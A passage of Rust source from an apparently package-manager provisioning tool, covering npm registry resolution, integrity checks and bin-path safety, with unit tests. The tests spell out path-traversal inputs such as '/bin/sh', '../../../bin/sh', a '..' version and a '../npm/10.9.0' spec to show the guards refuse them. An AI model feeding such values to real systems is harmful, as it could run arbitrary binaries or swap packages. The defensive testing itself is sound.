    // feeds a raw registry value here; reject anything that could escape the join.
    if !validate_version(version) {
        bail!(
            "registry returned an unsafe version string {version:?} — refusing to use it as a store path"
        );
    }
    let dist = meta
        .get("dist")
        .with_context(|| format!("version {version} has no \"dist\" object"))?;
    let tarball = dist
        .get("tarball")
        .and_then(Value::as_str)
        .with_context(|| format!("version {version} has no dist.tarball"))?
        .to_string();
    let integrity = parse_integrity(dist)
        .with_context(|| format!("version {version} has no usable dist integrity"))?;
    let bin_subpath = bin_subpath(meta)
        .with_context(|| format!("version {version} has no resolvable bin entry to run"))?;
    Ok(VersionDist {
        version: version.to_string(),
        tarball,
        integrity,
        bin_subpath,
    })
}

/// Prefer sha512 from the SRI `dist.integrity` (it may list several algorithms
/// space-separated — pick the sha512 entry), then fall back to the hex
/// `dist.shasum` (sha1).
fn parse_integrity(dist: &Value) -> Option<Integrity> {
    if let Some(sri) = dist.get("integrity").and_then(Value::as_str)
        && let Some(integrity) = parse_sri(sri)
    {
        return Some(integrity);
    }
    dist.get("shasum")
        .and_then(Value::as_str)
        .map(|hex| Integrity::Sha1(hex.to_string()))
}

/// The sha512 digest of an SRI string (`sha512-<base64>`, possibly one of several
/// space-separated hashes) — the only algorithm the registry and lockfiles use.
pub(crate) fn parse_sri(sri: &str) -> Option<Integrity> {
    sri.split_whitespace()
        .find_map(|tok| tok.strip_prefix("sha512-"))
        .map(|b64| Integrity::Sha512(b64.to_string()))
}

/// The bin path to run, relative to the package root. npm's `bin` is either a
/// string (single bin == the package name) or a map of `name -> path`; for a PM
/// the entry whose key matches the package `name` is the launcher, with the
/// sole-entry and single-string forms as fallbacks. Works on a packument
/// `versions[X.Y.Z]` entry and on an installed `package/package.json` alike —
/// both carry the same `name` + `bin` shape (the cache-first path reads the
/// latter to avoid the network).
pub(crate) fn bin_subpath(meta: &Value) -> Option<PathBuf> {
    let bin = meta.get("bin")?;
    if let Some(path) = bin.as_str() {
        return node_bin_subpath(meta, path);
    }
    let map = bin.as_object()?;
    // Berry's `@yarnpkg/cli-dist` names its launcher `yarn` (beside `yarnpkg`).
    let name = match meta.get("name").and_then(Value::as_str) {
        Some("@yarnpkg/cli-dist") => Some("yarn"),
        other => other,
    };
    let chosen = name
        .and_then(|n| map.get(n))
        .or_else(|| (map.len() == 1).then(|| map.values().next()).flatten())?;
    node_bin_subpath(meta, chosen.as_str()?)
}

fn node_bin_subpath(meta: &Value, path: &str) -> Option<PathBuf> {
    // pnpm 12's bin map points at a native placeholder and shell wrappers.
    // Provisioning skips preinstall; its Corepack launchers bootstrap the binary.
    let path = match (meta.get("name").and_then(Value::as_str), path) {
        (Some("pnpm"), "pnpm" | "./pnpm") => "bin/pnpm.mjs",
        (Some("pnpm"), "pnpx" | "./pnpx") => "bin/pnpx.mjs",
        _ => path,
    };
    safe_bin_subpath(path)
}

/// Defense-in-depth gate on a registry-declared bin path before it becomes an
/// EXECUTED target. The packument's `bin` is attacker-controlled under a
/// compromised/MITM'd registry, and the runnable path is built as
/// `<store>/<version>/package/<bin_subpath>` then run; because `Path::join`
/// discards the base on an absolute component, an absolute entry (`/bin/sh`) or
/// one with `..` traversal would point the executed target OUTSIDE the package
/// dir, gated only by `is_file()`. Reject (drop to `None` — a malformed/malicious
/// bin surfaces as the consumers' existing "no resolvable bin" error) rather than
/// silently rewriting the path. The `Component` scan is stricter than
/// `Path::is_absolute` and platform-correct: it also catches a Windows
/// drive-relative (`C:foo` → `Prefix`) or root-relative (`\foo` → `RootDir`)
/// entry that `is_absolute()` misses, and rejects any `..` segment.
fn safe_bin_subpath(raw: &str) -> Option<PathBuf> {
    let path = PathBuf::from(raw);
    let escapes = path.components().any(|c| {
        matches!(
            c,
            Component::Prefix(_) | Component::RootDir | Component::ParentDir
        )
    });
    (!escapes && !path.as_os_str().is_empty()).then_some(path)
}

/// The bin path of a NAMED entry in a `bin` map (`npx`, `pnpx`, `yarnpkg`) —
/// the shim's seam for a package's SIBLING launchers, where [`bin_subpath`]
/// picks the entry named for the package itself (see `shim::sibling_bin`).
/// The string form declares a single bin named after the package, so it
/// matches only when `entry` IS the package name. Works on a packument
/// `versions[X.Y.Z]` entry and an installed `package/package.json` alike.
pub(crate) fn named_bin_subpath(meta: &Value, entry: &str) -> Option<PathBuf> {
    let bin = meta.get("bin")?;
    if let Some(path) = bin.as_str() {
        if meta.get("name").and_then(Value::as_str) != Some(entry) {
            return None;
        }
        return node_bin_subpath(meta, path);
    }
    node_bin_subpath(meta, bin.as_object()?.get(entry)?.as_str()?)
}

/// npm's abbreviated ("corgi") packument media type. Same `dist-tags` /
/// `versions[]` / `dist` / `bin` shape [`resolve_dist`] consumes, at a fraction
/// of the bytes — the full `npm` packument is ~25 MB identity-encoded, the corgi
/// form ~2.4 MB. The public registry and the mainstream private ones (Verdaccio,
/// Artifactory, GitHub Packages) honor it; a registry that ignores the `Accept`
/// header serves the full document, which resolves identically.
const CORGI_ACCEPT: &str = "application/vnd.npm.install-v1+json";

/// Networked wrapper: resolve `spec` against `cfg.base` (presenting `cfg.auth`
/// to an auth-required mirror). `pkg` is the package name (`pnpm`, `npm`,
/// `yarn`). The resolved `dist.tarball` is rewritten onto the configured
/// registry's origin ([`rewrite_tarball_origin`]) so a mirrored install fetches
/// the tarball from the same host the metadata came from, not a hardcoded
/// public URL.
///
/// An exact version or dist-tag resolves via `GET /{pkg}/{spec}` — the
/// registry's version-manifest endpoint, a few KB — because the shim's dynamic
/// default re-resolves `latest` on real invocations and paying a whole packument
/// per call was the dominant cost of #491 (25 MB, uncompressed, per `npx` run).
/// Only a RANGE needs the version-enumerating packument, fetched with the corgi
/// `Accept`. A registry that doesn't implement the version endpoint — an HTTP
/// error, or a 200 whose body isn't a usable manifest (a path-prefix proxy
/// serving the whole packument, an HTML error page) — falls back to the
/// packument, so no registry the packument path handled regresses. A TRANSPORT
/// failure (host unreachable) propagates instead, since the packument fetch
/// would only re-run the same doomed connect (and take its own retries doing it).
///
/// The manifest must name `pkg` itself. `spec` is a project's pin text (or a
/// `nub pm use` argument) spliced into a URL path, and the HTTP client resolves
/// dot segments, so `pnpm@../npm/10.9.0` fetches npm's manifest. Without the
/// check, that package installs into the store as pnpm 10.9.0, where every
/// later exact `pnpm@10.9.0` pin on the machine takes it as a cache hit.
pub fn resolve_version_authed(cfg: &RegistryConfig, pkg: &str, spec: &str) -> Result<VersionDist> {
    let dist = resolve_version_unchecked(cfg, pkg, spec)?;
    // An exact request is answered by that version or not at all. A registry
    // that returns another one (a version manifest naming a different version,
    // or a packument missing the key, whose fallback reads the spec as a caret
    // range) would otherwise be installed, and checked, as a release nobody
    // pinned.
    let spec = aube_semver::js_trim(spec);
    if semver::Version::parse(spec).is_ok() && dist.version != spec {
        bail!(
            "the registry answered {pkg}@{spec} with version {} — refusing a release other than the one pinned",
            dist.version
        );
    }
    Ok(dist)
}

fn resolve_version_unchecked(cfg: &RegistryConfig, pkg: &str, spec: &str) -> Result<VersionDist> {
    let spec = aube_semver::js_trim(spec);
    let base = cfg.base.trim_end_matches('/');
    let is_exact = semver::Version::parse(spec).is_ok();
    let is_range = !is_exact && PmRange::parse(spec).is_some();
    if !is_range {
        let url = format!("{base}/{pkg}/{spec}");
        match download::fetch_text_accept_auth(&url, None, cfg.auth.as_ref()) {
            Ok(body) => {
                if let Ok(meta) = serde_json::from_str::<Value>(&body)
                    && meta.get("name").and_then(Value::as_str) == Some(pkg)
                    && let Ok(mut dist) = resolve_dist_from_version_manifest(&meta)
                {
                    dist.tarball = rewrite_tarball_origin(&dist.tarball, &cfg.base);
                    return Ok(dist);
                }
                // 200 but not this package's version manifest → packument
                // fallback below.
            }
            Err(e) if e.status.is_none() => {
                return Err(e.error).with_context(|| format!("fetching {url}"));
            }
            Err(_) => {} // endpoint unsupported/404 on this registry → packument
        }
    }
    let url = format!("{base}/{pkg}");
    let body = download::fetch_text_accept_auth(&url, Some(CORGI_ACCEPT), cfg.auth.as_ref())
        .map_err(|e| e.error)
        .with_context(|| format!("fetching packument {url}"))?;
    let packument: Value =
        serde_json::from_str(&body).with_context(|| format!("parsing packument {url}"))?;
    let mut dist =
        resolve_dist(&packument, spec).with_context(|| format!("resolving {pkg}@{spec}"))?;
    dist.tarball = rewrite_tarball_origin(&dist.tarball, &cfg.base);
    Ok(dist)
}

/// Build a [`VersionDist`] from a VERSION-MANIFEST document (`GET
/// /{pkg}/{version-or-tag}`) — the same `name`/`bin`/`dist` shape as one
/// packument `versions[]` entry, plus its own top-level `version`. PURE — no
/// network — so the parsing is unit-tested offline. Routes through
/// [`dist_from_meta`], the single `VersionDist` chokepoint, so the
/// store-path guard ([`validate_version`]) and the bin-path guard apply to this
/// server-controlled document exactly as to a packument.
pub fn resolve_dist_from_version_manifest(meta: &Value) -> Result<VersionDist> {
    let version = meta
        .get("version")
        .and_then(Value::as_str)
        .context("version manifest has no \"version\" field")?;
    dist_from_meta(version, meta)
}

/// Verify a downloaded tarball against its dist integrity. Fail-closed: a mismatch
/// (or an unreadable file) is an error, and the caller verifies BEFORE extracting.
/// sha512 is checked when present; sha1 only for publishes that lack `integrity`.
///
/// The expected sha512 is the registry's base64 SRI payload — decoded to raw
/// bytes and compared against the raw digest, so there's no base64-vs-base64
/// canonicalization risk (and no base64 *encoder* dependency).
pub fn verify_integrity(file: &std::path::Path, want: &Integrity) -> Result<()> {
    let bytes = std::fs::read(file).with_context(|| format!("reading {}", file.display()))?;
    match want {
        Integrity::Sha512(expected_b64) => {
            let expected = base64_decode(expected_b64)
                .with_context(|| format!("decoding sha512 SRI for {}", file.display()))?;
            let got = Sha512::digest(&bytes);
            if got.as_slice() != expected.as_slice() {
                bail!(
                    "sha512 integrity mismatch for {}: expected sha512-{expected_b64}, got sha512-{}",
                    file.display(),
                    base64_encode(&got)
                );
            }
        }
        Integrity::Sha1(expected_hex) => {
            let got = super::hex_lower(&Sha1::digest(&bytes));
            if !got.eq_ignore_ascii_case(expected_hex) {
                bail!(
                    "sha1 integrity mismatch for {}: expected {expected_hex}, got {got}",
                    file.display()
                );
            }
        }
    }
    Ok(())
}

const B64: &[u8; 64] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";

/// Standard-alphabet base64 decode (the SRI form npm publishes — padded, `+/`).
/// Small and self-contained so verification needs no base64 *crate*; only the
/// alphabet npm uses is accepted (`-_` URL-safe or stray chars are rejected).
fn base64_decode(s: &str) -> Result<Vec<u8>> {
    let s = s.trim_end_matches('=');
    let mut out = Vec::with_capacity(s.len() * 3 / 4);
    let mut acc = 0u32;
    let mut bits = 0u32;
    for ch in s.bytes() {
        let val = B64
            .iter()
            .position(|&c| c == ch)
            .with_context(|| format!("invalid base64 character {:?}", ch as char))?
            as u32;
        acc = (acc << 6) | val;
        bits += 6;
        if bits >= 8 {
            bits -= 8;
            out.push((acc >> bits) as u8);
        }
    }
    Ok(out)
}

/// Standard-alphabet base64 encode — builds the Basic credential from a
/// username + password, and renders the *actual* digest in an integrity
/// mismatch message.
fn base64_encode(bytes: &[u8]) -> String {
    let mut out = String::with_capacity(bytes.len().div_ceil(3) * 4);
    for chunk in bytes.chunks(3) {
        let b = [
            chunk[0],
            *chunk.get(1).unwrap_or(&0),
            *chunk.get(2).unwrap_or(&0),
        ];
        let n = (u32::from(b[0]) << 16) | (u32::from(b[1]) << 8) | u32::from(b[2]);
        for i in 0..4 {
            if i <= chunk.len() {
                out.push(B64[((n >> (18 - i * 6)) & 0x3f) as usize] as char);
            } else {
                out.push('=');
            }
        }
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;

    /// A small packument in the real registry shape: a `dist-tags` map and a
    /// `versions` object whose entries carry `dist.{tarball,integrity,shasum}` and
    /// `bin`. Mixed integrity coverage: 10.0.0 has sha512, 8.0.0 is sha1-only.
    const PACKUMENT: &str = r#"{
        "name": "pnpm",
        "dist-tags": { "latest": "10.0.0", "next": "11.0.0-rc.1" },
        "versions": {
            "8.0.0": {
                "name": "pnpm",
                "bin": { "pnpm": "bin/pnpm.cjs", "pnpx": "bin/pnpx.cjs" },
                "dist": {
                    "tarball": "https://registry.npmjs.org/pnpm/-/pnpm-8.0.0.tgz",
                    "shasum": "0123456789abcdef0123456789abcdef01234567"
                }
            },
            "9.5.0": {
                "name": "pnpm",
                "bin": { "pnpm": "bin/pnpm.cjs" },
                "dist": {
                    "tarball": "https://registry.npmjs.org/pnpm/-/pnpm-9.5.0.tgz",
                    "integrity": "sha512-AAAA",
                    "shasum": "aaaa"
                }
            },
            "10.0.0": {
                "name": "pnpm",
                "bin": { "pnpm": "bin/pnpm.cjs" },
                "dist": {
                    "tarball": "https://registry.npmjs.org/pnpm/-/pnpm-10.0.0.tgz",
                    "integrity": "sha512-BBBB",
                    "shasum": "bbbb"
                }
            },
            "11.0.0-rc.1": {
                "name": "pnpm",
                "bin": { "pnpm": "bin/pnpm.cjs" },
                "dist": {
                    "tarball": "https://registry.npmjs.org/pnpm/-/pnpm-11.0.0-rc.1.tgz",
                    "integrity": "sha512-CCCC"
                }
            }
        }
    }"#;

    fn packument() -> Value {
        serde_json::from_str(PACKUMENT).unwrap()
    }

    #[test]
    fn resolves_exact_dist_tag_and_range_to_the_right_version() {
        let p = packument();

        // Exact: verbatim key, sha512 chosen over the sibling shasum.
        let exact = resolve_dist(&p, "9.5.0").unwrap();
        assert_eq!(exact.version, "9.5.0");
        assert_eq!(exact.integrity, Integrity::Sha512("AAAA".into()));
        assert_eq!(exact.bin_subpath, PathBuf::from("bin/pnpm.cjs"));

        // dist-tag: `latest` resolves to its mapped concrete version.
        assert_eq!(resolve_dist(&p, "latest").unwrap().version, "10.0.0");

        // Range: highest satisfying STABLE key (the rc is not in range for ^9).
        assert_eq!(resolve_dist(&p, "^9").unwrap().version, "9.5.0");
        // Bare-major range picks the newest 10.x, not the 11 rc.
        assert_eq!(resolve_dist(&p, "10").unwrap().version, "10.0.0");
        // node-semver space-separated comparators (`>=9 <10`) — npm/devEngines
        // write these; Cargo's semver needs commas, so the normalizer bridges it.
        assert_eq!(resolve_dist(&p, ">=9 <10").unwrap().version, "9.5.0");
    }

    #[test]
    fn version_manifest_resolves_through_the_same_guards_as_a_packument() {
        // The version-manifest endpoint (`GET /{pkg}/{version-or-tag}`) returns
        // one versions[] entry with its own top-level "version" — the fast path
        // for exact/tag specs (#491). It must flow through dist_from_meta, the
        // VersionDist chokepoint, so the store-path guard holds.
        let meta: Value = serde_json::from_str(
            r#"{
                "name": "npm", "version": "12.0.1",
                "bin": { "npm": "bin/npm-cli.js", "npx": "bin/npx-cli.js" },
                "dist": {
                    "tarball": "https://registry.npmjs.org/npm/-/npm-12.0.1.tgz",
                    "integrity": "sha512-DDDD"
                }
            }"#,
        )
        .unwrap();
        let dist = resolve_dist_from_version_manifest(&meta).unwrap();
        assert_eq!(dist.version, "12.0.1");
        assert_eq!(dist.integrity, Integrity::Sha512("DDDD".into()));
        assert_eq!(dist.bin_subpath, PathBuf::from("bin/npm-cli.js"));

        // No "version" field → error, never a guessed store path.
        let no_version: Value = serde_json::from_str(r#"{ "name": "npm" }"#).unwrap();
        assert!(resolve_dist_from_version_manifest(&no_version).is_err());

        // A server-controlled version that would escape the store join is
        // refused — same F0c posture as the packument dist-tag branch.
        let escaping: Value = serde_json::from_str(
            r#"{ "name": "npm", "version": "..", "bin": "bin/npm-cli.js",
                 "dist": { "tarball": "https://x/t.tgz", "integrity": "sha512-EEEE" } }"#,
        )
        .unwrap();
        let err = resolve_dist_from_version_manifest(&escaping)
            .unwrap_err()
            .to_string();
        assert!(
            err.contains("unsafe version string"),
            "escaping version must be refused: {err}"
        );
    }

    /// A loopback registry answering `GET /pnpm` with a one-version pnpm
    /// packument and every other path with npm's 10.9.0 version manifest. The
    /// accept loop rides a detached thread for the rest of the test process.
    fn mock_registry_with_a_foreign_version_manifest() -> String {
        use std::io::{Read as _, Write as _};
        let listener = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
        let port = listener.local_addr().unwrap().port();
        let manifest = |name: &str| {
            format!(
                r#"{{ "name": "{name}", "version": "10.9.0", "bin": {{ "{name}": "bin/{name}.js" }},
                     "dist": {{ "tarball": "http://127.0.0.1:{port}/{name}/-/{name}-10.9.0.tgz",
                                "integrity": "sha512-AAAA" }} }}"#
            )
        };
        let packument = format!(
            r#"{{ "name": "pnpm", "versions": {{ "10.9.0": {} }} }}"#,
            manifest("pnpm")
        );
        let foreign = manifest("npm");
        std::thread::spawn(move || {
            for conn in listener.incoming() {
                let Ok(mut conn) = conn else { break };
                let mut buf = [0u8; 4096];
                let n = conn.read(&mut buf).unwrap_or(0);
                let head = String::from_utf8_lossy(&buf[..n]);
                let body = if head.starts_with("GET /pnpm ") {
                    &packument
                } else {
                    &foreign
                };
                let _ = conn.write_all(
                    format!(
                        "HTTP/1.1 200 OK\r\ncontent-type: application/json\r\n\
                         content-length: {}\r\nconnection: close\r\n\r\n{body}",
                        body.len()
                    )
                    .as_bytes(),
                );
            }
        });
        format!("http://127.0.0.1:{port}")
    }

    #[test]
    fn a_version_manifest_naming_another_package_is_never_used() {
        let cfg = RegistryConfig {
            base: mock_registry_with_a_foreign_version_manifest(),
            auth: None,
        };
        // The version endpoint answers with npm's manifest, so the exact pin
        // resolves through pnpm's own packument instead.
        let dist = resolve_version_authed(&cfg, "pnpm", "10.9.0").unwrap();
        assert!(
            dist.tarball.ends_with("/pnpm/-/pnpm-10.9.0.tgz"),
            "an exact pin must resolve to pnpm's tarball, not npm's: {}",
            dist.tarball
        );
        // A spec that walks out of `/pnpm/` reaches npm's manifest over the
        // wire; it must fail rather than install npm as pnpm 10.9.0.
        let err = resolve_version_authed(&cfg, "pnpm", "../npm/10.9.0").unwrap_err();
        assert!(
            format!("{err:#}").contains("resolving pnpm@../npm/10.9.0"),
            "a traversing spec must fail to resolve: {err:#}"
        );
    }

    #[test]
    fn registry_resolution_reads_npm_range_grammar() {
        let meta = |v: &str| {
            serde_json::json!({
                "name": "pnpm",
                "bin": { "pnpm": "bin/pnpm.cjs" },
                "dist": { "tarball": format!("https://r/pnpm-{v}.tgz"), "shasum": "00" }
            })
        };
        let packument = serde_json::json!({
            "dist-tags": { "latest": "13.0.0" },
            "versions": {
                "11.19.0": meta("11.19.0"),
                "11.29.0": meta("11.29.0"),
                "12.23.0": meta("12.23.0"),
                "13.0.0": meta("13.0.0")
            }
        });
        let pick = |spec: &str| resolve_dist(&packument, spec).map(|d| d.version);
        assert_eq!(pick("^11.20.0 || ^12.0.0").unwrap(), "12.23.0");
        assert_eq!(pick("11.20.0 - 11.29.0").unwrap(), "11.29.0");
        // npm reads the first set as empty, so only the second can match.
        assert_eq!(pick(">=11.29.0 <=11.20.* || 11.19.0").unwrap(), "11.19.0");
        assert!(pick(">=12 <11").is_err());
        // Trimmed as JavaScript trims, as the lockfile check reads the range:
        // U+FEFF is whitespace there, U+0085 is not.
        assert_eq!(
            pick("\u{FEFF}^11.20.0 || ^12.0.0\u{FEFF}").unwrap(),
            "12.23.0"
        );
        assert!(pick("\u{85}^11.20.0").is_err());
        assert!(pick("^11.20.0\u{85}").is_err());
    }

    /// A range npm rejects is rejected, never rewritten into one it accepts,
    /// and no part's arithmetic can overflow. Verdicts are npm `semver`
    /// 7.8.6's `validRange` and `satisfies`.
    #[test]
    fn pm_ranges_reject_what_npm_rejects() {
        for spec in [
            "<=11.029",
            "1.02.3",
            "<=01",
            "~1.02",
            "<=99999999999999999999",
            "<=18446744073709551615",
            "^18446744073709551615",
            "<=9007199254740991",
        ] {
            assert!(PmRange::parse(spec).is_none(), "{spec}");
        }
        let v = |s: &str| semver::Version::parse(s).unwrap();
        let empty = PmRange::parse(">=11.29.0 <=11.20.0").expect("npm accepts an empty set");
        assert!(
            ["11.0.0", "11.20.0", "11.29.0", "12.0.0"]
                .iter()
                .all(|x| !empty.matches(&v(x)))
        );
        let either = PmRange::parse(">=11.29.0 <=11.20.* || 11.15.0").expect("parses");
        assert!(either.matches(&v("11.15.0")));
        assert!(!either.matches(&v("11.20.0")) && !either.matches(&v("11.29.0")));
    }

    /// Every range × version verdict here is npm's own: `semver` 7.8.6's
    /// `satisfies`, recorded 2026-11-23. A comma-separated range, which npm
    /// rejects, keeps Cargo's reading, as before npm's grammar was used.
    #[test]
    fn pm_ranges_match_npm_semver() {
        let versions = [
            "10.0.0",
            "11.0.0-rc.1",
            "11.0.0",
            "11.2.0",
            "11.2.3",
            "11.2.9",
            "11.3.0",
            "11.29.0",
            "11.29.5",
            "11.30.0",
            "12.0.0-rc.1",
            "12.0.0",
            "13.0.0",
        ];
        let npm = [
            ("<=11", "YnYYYYYYYYnnn"),
            ("<= 11", "YnYYYYYYYYnnn"),
            ("<=11.x", "YnYYYYYYYYnnn"),
            ("<=11.*", "YnYYYYYYYYnnn"),
            ("<=11.2", "YnYYYYnnnnnnn"),
            ("<=11.2.x", "YnYYYYnnnnnnn"),
            ("<=11.2.3", "YnYYYnnnnnnnn"),
            ("<11", "Ynnnnnnnnnnnn"),
            ("<11.2", "YnYnnnnnnnnnn"),
            (">11", "nnnnnnnnnnnYY"),
            (">11.2", "nnnnnnYYYYnYY"),
            (">=11.x", "nnYYYYYYYYnYY"),
            ("~11.2", "nnnYYYnnnnnnn"),
            ("^11.2", "nnnYYYYYYYnnn"),
            (">=9 <=11", "YnYYYYYYYYnnn"),
            ("<=11 || >=13", "YnYYYYYYYYnnY"),
            (">=11.20.0 <=11.29", "nnnnnnnYYnnnn"),
            ("11.20.0 - 11.29", "nnnnnnnYYnnnn"),
            ("^11.20.0 || ^12.0.0", "nnnnnnnYYYnYn"),
        ];
        for (range, row) in npm {
            let parsed = PmRange::parse(range).unwrap_or_else(|| panic!("{range} parses"));
            for (version, want) in versions.iter().zip(row.chars()) {
                let got = parsed.matches(&semver::Version::parse(version).unwrap());
                assert_eq!(got, want == 'Y', "{range} against {version}");
            }
        }
        let comma = PmRange::parse(">=11.25.0, <12.0.0").expect("comma range parses");
        assert!(!comma.matches(&semver::Version::parse("11.20.0").unwrap()));
        assert!(comma.matches(&semver::Version::parse("11.29.0").unwrap()));
    }

    #[test]
    fn pm_ranges_read_npm_grammar() {
        let v = |s: &str| semver::Version::parse(s).unwrap();
        let allows = |spec: &str, version: &str| {
            PmRange::parse(spec)
                .unwrap_or_else(|| panic!("{spec} parses"))
                .matches(&v(version))
        };
        // Ranges Cargo's grammar can't read, which pnpm writes and accepts.
        assert!(allows("11.20.0 - 11.29.0", "11.29.0"));
        assert!(!allows("11.20.0 - 11.29.0", "11.29.1"));
        assert!(allows("^11.20.0 || ^12.0.0", "12.23.0"));
        assert!(!allows("^11.20.0 || ^12.0.0", "11.19.0"));
        // The forms read before keep their meaning.
        assert!(allows(">= 9 < 10", "9.5.0") && !allows(">= 9 < 10", "10.0.0"));
        assert!(allows("9.1.0", "9.1.0") && !allows("9.1.0", "9.1.1"));
        assert!(allows("9.1", "9.1.7") && !allows("9.1", "9.2.0"));
        assert!(allows("10", "10.4.0") && allows(">=9, <11", "10.0.0"));
        assert!(!allows("^11.0.0", "11.1.0-rc.1"));
        // Dist-tags are not ranges.
        for tag in ["latest", "next", "berry", "stable"] {
            assert!(PmRange::parse(tag).is_none(), "{tag}");
        }
    }

    #[test]
    fn normalize_range_keeps_a_spaced_operator_on_its_version() {
        assert_eq!(normalize_range(">= 9 < 10"), ">=9, <10");
        assert_eq!(normalize_range("^ 9"), "^9");
        assert!(semver::VersionReq::parse(&normalize_range(">= 9 < 10")).is_ok());
    }

    #[test]
    fn normalize_range_bridges_space_separated_comparators_only() {
        // Space-separated comparators → comma form (the only translation).
        assert_eq!(normalize_range(">=9 <11"), ">=9, <11");
        assert_eq!(normalize_range(">=9   <11"), ">=9, <11"); // runs of space collapse
        // Single comparators and bare majors pass through untouched.
        assert_eq!(normalize_range("^9"), "^9");
        assert_eq!(normalize_range("10"), "10");
        // A bare full or partial version gets node-semver's meaning, not
        // Cargo's caret: exactly `9.1.0`, and `9.1.x`.
        assert_eq!(normalize_range("9.1.0"), "=9.1.0");
        assert_eq!(normalize_range("9.1"), "~9.1");
        assert_eq!(normalize_range(">=9 9.1.0"), ">=9, =9.1.0");
        assert_eq!(normalize_range("9.1.x"), "9.1.x");
        // An already-comma'd spec is left alone (no double-comma).
        assert_eq!(normalize_range(">=9, <11"), ">=9, <11");
    }

    #[test]
    fn nonexistent_exact_and_unsatisfiable_range_error() {
        let p = packument();
        // An unpublished exact version errors rather than resolving the newest
        // release above it (9.5.0 here, under Cargo's caret reading of `9.1.0`),
        // and a partial version stays within its minor.
        for spec in ["9.1.0", "9.9.9", "9.4"] {
            assert!(
                resolve_dist(&p, spec).is_err(),
                "{spec} must not resolve to a different published version"
            );
        }
        // A range with no matching key errors naming the spec.
        let err = resolve_dist(&p, ">=20").unwrap_err().to_string();
        assert!(
            err.contains(">=20"),
            "error names the unsatisfiable spec: {err}"
        );
    }

    #[test]
    fn sha1_only_publish_falls_back_to_shasum() {
        // 8.0.0 has no `integrity` — the resolver must fall back to dist.shasum.
        let dist = resolve_dist(&packument(), "8.0.0").unwrap();
        assert_eq!(
            dist.integrity,
            Integrity::Sha1("0123456789abcdef0123456789abcdef01234567".into())
        );
    }

    #[test]
    fn bin_subpath_picks_the_entry_named_for_the_package() {
        // 8.0.0's bin map has two entries; the one keyed by the package name wins.
        let dist = resolve_dist(&packument(), "8.0.0").unwrap();
        assert_eq!(dist.bin_subpath, PathBuf::from("bin/pnpm.cjs"));

        // Berry's package isn't named for its launcher; `yarn` is picked out of
        // the two-entry map. (The published map points both entries at
        // `bin/yarn.js`; distinct paths here show which entry won.)
        let berry = serde_json::json!({
            "name": "@yarnpkg/cli-dist",
            "bin": { "yarn": "bin/yarn.js", "yarnpkg": "bin/yarnpkg.js" }
        });
        assert_eq!(bin_subpath(&berry), Some(PathBuf::from("bin/yarn.js")));
    }

    #[test]
    fn pnpm_native_placeholders_resolve_to_node_launchers() {
        for prefix in ["", "./"] {
            let meta = serde_json::json!({
                "name": "pnpm",
                "version": "12.0.0",
                "bin": {
                    "pnpm": format!("{prefix}pnpm"),
                    "pnpx": format!("{prefix}pnpx")
                },
                "dist": {
                    "tarball": "https://registry.npmjs.org/pnpm/-/pnpm-12.0.0.tgz",
                    "integrity": "sha512-deadbeef"
                }
            });
            let dist = resolve_dist_from_version_manifest(&meta).unwrap();
            assert_eq!(dist.bin_subpath, PathBuf::from("bin/pnpm.mjs"));
            for entry in ["pnpm", "pnpx"] {
                assert_eq!(
                    named_bin_subpath(&meta, entry),
                    Some(PathBuf::from(format!("bin/{entry}.mjs"))),
                    "{entry} must use the Node launcher, not the native placeholder"
                );
            }
            assert_eq!(named_bin_subpath(&meta, "missing"), None);

            let single = serde_json::json!({
                "name": "pnpm",
                "bin": format!("{prefix}pnpm")
            });
            assert_eq!(bin_subpath(&single), Some(PathBuf::from("bin/pnpm.mjs")));
            assert_eq!(
                named_bin_subpath(&single, "pnpm"),
                Some(PathBuf::from("bin/pnpm.mjs"))
            );
            assert_eq!(named_bin_subpath(&single, "pnpx"), None);
        }

        let other = serde_json::json!({
            "name": "other",
            "bin": { "other": "pnpm", "pnpx": "pnpx" }
        });
        assert_eq!(bin_subpath(&other), Some(PathBuf::from("pnpm")));
        assert_eq!(
            named_bin_subpath(&other, "pnpx"),
            Some(PathBuf::from("pnpx"))
        );
    }

    #[test]
    fn named_bin_subpath_picks_arbitrary_entries_but_string_form_only_the_package_name() {
        // The map form: any entry resolves by name (the npx/pnpx seam).
        let meta: Value = serde_json::json!({
            "name": "npm",
            "bin": { "npm": "bin/npm-cli.js", "npx": "bin/npx-cli.js" }
        });
        assert_eq!(
            named_bin_subpath(&meta, "npx"),
            Some(PathBuf::from("bin/npx-cli.js"))
        );
        assert_eq!(
            named_bin_subpath(&meta, "corepack"),
            None,
            "an entry the package doesn't declare is a miss, not a guess"
        );

        // The string form declares a single bin named for the PACKAGE — it
        // satisfies only that name.
        let meta: Value = serde_json::json!({ "name": "yarn", "bin": "bin/yarn.js" });
        assert_eq!(
            named_bin_subpath(&meta, "yarn"),
            Some(PathBuf::from("bin/yarn.js"))
        );
        assert_eq!(
            named_bin_subpath(&meta, "yarnpkg"),
            None,
            "a string-form bin must not satisfy a sibling entry name"
        );
    }

    #[test]
    fn bin_subpath_rejects_a_path_that_escapes_the_package_dir() {
        // The executed target is built as `<store>/<version>/package/<bin_subpath>`;
        // an absolute or `..`-laden registry `bin` would escape that dir. Both the
        // string and map forms, for both resolvers, must drop to None — never an
        // out-of-package PathBuf the caller would `is_file()`-gate and run.
        for bad in [
            "/bin/sh",
            "../../../bin/sh",
            "bin/../../escape",
            "/abs/cli.js",
        ] {
            assert_eq!(
                bin_subpath(&serde_json::json!({ "name": "pnpm", "bin": bad })),
                None,
                "string-form bin {bad:?} escapes the package dir and must be rejected"
            );
            assert_eq!(
                bin_subpath(&serde_json::json!({ "name": "pnpm", "bin": { "pnpm": bad } })),
                None,
                "map-form bin {bad:?} escapes the package dir and must be rejected"
            );
            assert_eq!(
                named_bin_subpath(
                    &serde_json::json!({ "name": "pnpm", "bin": { "pnpx": bad } }),
                    "pnpx"
                ),
                None,
                "named bin {bad:?} escapes the package dir and must be rejected"
            );
        }

        // A normal relative bin (with or without a subdir) still resolves.
        assert_eq!(
            bin_subpath(&serde_json::json!({ "name": "pnpm", "bin": "bin/pnpm.cjs" })),
            Some(PathBuf::from("bin/pnpm.cjs"))
        );
        assert_eq!(
            bin_subpath(&serde_json::json!({ "name": "cli", "bin": "cli.js" })),
            Some(PathBuf::from("cli.js"))
        );
    }

    #[test]
    fn resolve_dist_errors_gracefully_on_an_escaping_bin() {
        // The full resolver (the source feeding all three execution-target joins in
